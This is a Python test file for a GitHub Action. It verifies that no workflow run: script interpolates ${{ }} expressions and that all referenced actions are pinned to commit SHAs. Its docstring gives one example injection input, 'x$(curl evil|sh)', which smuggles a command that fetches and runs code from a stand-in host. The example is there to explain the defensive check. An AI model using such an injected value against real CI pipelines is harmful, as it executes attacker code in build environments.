"""No GitHub expression inside a shell script of the action or of a workflow.

GitHub substitutes ``${{ ... }}`` into a ``run:`` script before the shell reads
it, so an input such as ``diff-baseline-ref: "x$(curl evil|sh)"`` would run as
code. Inputs and step outputs must reach the shell through ``env:`` instead,
where they are plain data.
"""

from __future__ import annotations

import re
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
FILES = [ROOT / "action.yml", *sorted((ROOT / ".github" / "workflows").glob("*.yml"))]


def run_scripts(text: str) -> list[tuple[int, str]]:
    """(line number, script) of every ``run:`` value: one line, or a block scalar."""
    lines = text.splitlines()
    out = []
    for i, line in enumerate(lines):
        m = re.match(r"^(\s*(?:- )?)run:\s*(.*)$", line)
        if not m:
            continue
        # The body ends at the first line not deeper than the run key (not the dash).
        indent, value = len(m.group(1)), m.group(2)
        if value and value[0] not in "|>":
            out.append((i + 1, value))
            continue
        body = []
        for nxt in lines[i + 1 :]:
            if nxt.strip() and len(nxt) - len(nxt.lstrip()) <= indent:
                break
            body.append(nxt)
        out.append((i + 1, "\n".join(body)))
    return out


def test_parser_finds_both_forms() -> None:
    text = "steps:\n  - run: echo ${{ inputs.a }}\n  - name: b\n    run: |\n      echo ${{ inputs.b }}\n    env: {}\n"
    assert [s for _, s in run_scripts(text)] == ["echo ${{ inputs.a }}", "      echo ${{ inputs.b }}"]


def test_dash_run_block_stops_at_sibling_key() -> None:
    text = "steps:\n  - run: |\n      echo $A\n    env:\n      A: ${{ inputs.a }}\n"
    assert [s for _, s in run_scripts(text)] == ["      echo $A"]


def test_no_expression_in_any_run_script() -> None:
    found = [
        f"{f.relative_to(ROOT)}:{n}"
        for f in FILES
        for n, script in run_scripts(f.read_text(encoding="utf-8"))
        if "${{" in script
    ]
    assert found == [], f"move these values into env: {found}"


def test_actions_are_pinned_to_a_commit() -> None:
    for f in FILES:
        for ref in re.findall(r"uses:\s*([\w.-]+/[\w./-]+)@(\S+)", f.read_text(encoding="utf-8")):
            assert re.fullmatch(r"[0-9a-f]{40}", ref[1]), f"{f.name}: {ref[0]}@{ref[1]} is not pinned to a SHA"
